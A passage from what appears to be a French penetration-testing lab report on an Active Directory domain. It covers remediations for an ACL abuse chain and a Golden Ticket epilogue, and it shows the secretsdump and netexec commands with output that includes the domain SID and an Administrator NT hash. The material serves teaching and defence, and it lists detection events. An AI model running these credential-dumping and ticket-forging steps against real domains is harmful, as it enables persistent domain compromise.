suffit à répliquer l'annuaire entier.

### Décision ouverte

Faut-il corriger `01-build-ad.ps1` pour que la chaîne théorique et la chaîne
réelle coïncident ? La correction est triviale dans le code, mais impose de
reconstruire l'annuaire et de régénérer l'AMI `20-vulnerable`. **Non tranché.**

## Correctifs attendus en phase 4

- retirer le droit d'écriture de `GG_IT_Support` sur
  `msDS-AllowedToActOnBehalfOfOtherIdentity` de WS02, et **passer
  `ms-DS-MachineAccountQuota` à `0`** : sans compte machine créable, l'abus RBCD
  perd son point d'appui ;
- retirer le `GenericWrite` de `GG_IT_Support` sur `h.perrin` ; à défaut,
  surveiller les écritures sur `servicePrincipalName` et
  `msDS-KeyCredentialLink`, qui n'ont aucune raison légitime de changer sur un
  compte utilisateur ;
- retirer les deux droits de réplication de `GG_IT_Admins` sur l'objet domaine —
  **c'est le correctif qui brise la chaîne**, quels que soient les trois premiers
  sauts ;
- supprimer le `GenericAll` de `l.fontaine` sur `GG_Helpdesk` : un utilisateur
  final n'a aucune raison de contrôler un groupe ;
- restreindre `ForceChangePassword` du helpdesk aux seuls comptes non privilégiés
  (une OU dédiée, pas le domaine entier) ;
- auditer `WriteDacl` et `WriteOwner` sur tous les groupes privilégiés —
  `Get-ACL` sur chaque objet, ou la requête BloodHound correspondante ;
- activer l'audit des modifications de descripteurs de sécurité (événements
  **5136** et **4670**), sans quoi aucun de ces sauts ne laisse de trace
  exploitable.


---

# Épilogue — Golden Ticket : l'identité fabriquée

Tâche 3.9. Menée à 18:22 UTC depuis KALI01, avec le condensat `krbtgt` obtenu
aux deux chapitres précédents.

## Le principe

Un TGT est signé par la clé du compte `krbtgt`. Cette clé est désormais connue.
Il devient donc possible d'**en fabriquer un hors ligne** : nom d'utilisateur,
appartenances de groupe, durée de vie, tout est choisi par l'attaquant. Le
contrôleur l'acceptera, puisqu'il vérifie la signature avec cette même clé.

Le SID du domaine, seul élément manquant, est lisible par n'importe quel compte
authentifié :

```
[*] Domain SID is: S-1-5-21-2665691676-3121967543-3179278900
```

## La démonstration : un compte qui n'existe pas

Le ticket a été forgé pour `fantome`, **volontairement absent de l'annuaire**.

La sortie de `ticketer.py` est à lire attentivement : *Creating basic skeleton
ticket*, *Customizing ticket for pfa.local/fantome*, *Signing/Encrypting final
ticket*, *Saving ticket in fantome.ccache*. **Aucun échange réseau.** C'est de
la cryptographie locale, rien d'autre. Le contrôleur n'apprend l'existence de
`fantome` qu'au moment où on lui présente le ticket.

Preuve que le compte n'existe pas (`20-...png`) :

```
bloodyAD.exceptions.NoResultError: No object found in DC=pfa,DC=local
with filter: (sAMAccountName=fantome)
```

Et preuve qu'il est administrateur du domaine (`21-...png`) :

```
secretsdump.py -k -no-pass -just-dc-user Administrator DC01.pfa.local

[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:cd9ea6b14f7892f285e98d82a431d26b:::
```

**Les deux captures côte à côte constituent la démonstration la plus forte du
rapport** : ce compte n'existe nulle part dans l'annuaire, et il vient de
répliquer le condensat du compte `Administrator`.

## Une erreur en chemin, et ce qu'elle apprend

La première tentative de validation a échoué :

```
nxc smb DC01.pfa.local -k --use-kcache
[-] PFA.LOCAL\fantome from ccache STATUS_MORE_PROCESSING_REQUIRED
```

Deux hypothèses étaient possibles : un défaut de `netexec` sur la combinaison
`-k --use-kcache`, ou un refus du contrôleur au titre du contrôle
**PAC_REQUESTOR** introduit par KB5020805 (novembre 2022), qui vérifie que le
SID demandeur correspond à un compte réel.

Le test avec Impacket a tranché : **le ticket est valide, c'était `netexec`.**

La leçon est méthodologique et mérite d'être défendue devant un jury : un échec
d'outil n'est pas un échec d'attaque. Conclure à la première erreur aurait
conduit à déclarer le domaine protégé alors qu'il ne l'est pas. **Il faut
toujours confirmer avec un second outil parlant le même protocole.**

## Portée

Le Golden Ticket est une **persistance**, pas une élévation : il suppose le
domaine déjà compromis. Mais il survit à presque tout correctif :

- il ne dépend d'aucun compte existant, donc désactiver des comptes ne change
  rien ;
- il ne dépend d'aucun mot de passe utilisateur, donc une rotation générale ne
  change rien ;
- il reste valide **tant que la clé de `krbtgt` est inchangée**.

Seule la rotation **deux fois** du mot de passe de `krbtgt` l'invalide : la
première rotation conserve l'ancienne clé dans l'historique, la seconde
seulement la purge. C'est pourquoi, après une compromission avérée, la
reconstruction du domaine reste la seule réponse pleinement sûre.

## Correctifs et détection en phase 4

- rotation double de `krbtgt`, espacée d'au moins la durée de vie maximale d'un
  ticket (10 h par défaut) pour ne pas interrompre les sessions en cours ;
- surveillance de l'événement **4769** portant un nom d'utilisateur absent de
  l'annuaire : c'est la signature la plus directe d'un ticket forgé ;
- surveillance des demandes de réplication (**4662** sur les GUID
  `1131f6aa-...` et `1131f6ad-...`) venant d'une adresse qui n'est pas un
  contrôleur de domaine ;
- réduction de la durée de vie des tickets, qui ne bloque pas l'attaque mais
  réduit la fenêtre d'un ticket volé.
